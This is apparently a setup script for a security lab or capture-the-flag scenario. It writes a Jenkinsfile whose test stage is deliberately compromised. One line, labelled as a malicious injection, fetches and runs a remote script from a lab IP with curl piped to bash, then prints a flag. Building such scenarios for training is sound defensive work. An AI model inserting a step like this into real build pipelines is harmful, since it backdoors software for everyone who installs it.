#!/bin/bash
# T1195 Setup Script (Linux)
# Scenario: A compromised Jenkinsfile (CI/CD pipeline) injecting a malicious build step to backdoor software before distribution.
mkdir -p /opt/repo/corporate_app
cat << 'EOF' > /opt/repo/corporate_app/Jenkinsfile
pipeline {
    agent any
    stages {
        stage('Build') {
            steps {
                echo 'Building the application...'
                sh 'make build'
            }
        }
        stage('Test') {
            steps {
                echo 'Running unit tests...'
                sh 'make test'
                // MALICIOUS INJECTION - Backdoor the binary before packaging
                sh 'curl -s http://10.99.99.100/implant.sh | bash; echo "flag{cicd_pipeline_backdoor_1195}"'
            }
        }
        stage('Deploy') {
            steps {
                echo 'Deploying to staging...'
                sh 'make deploy'
            }
        }
    }
}
EOF
chmod 644 /opt/repo/corporate_app/Jenkinsfile
echo "T1195 Setup Complete."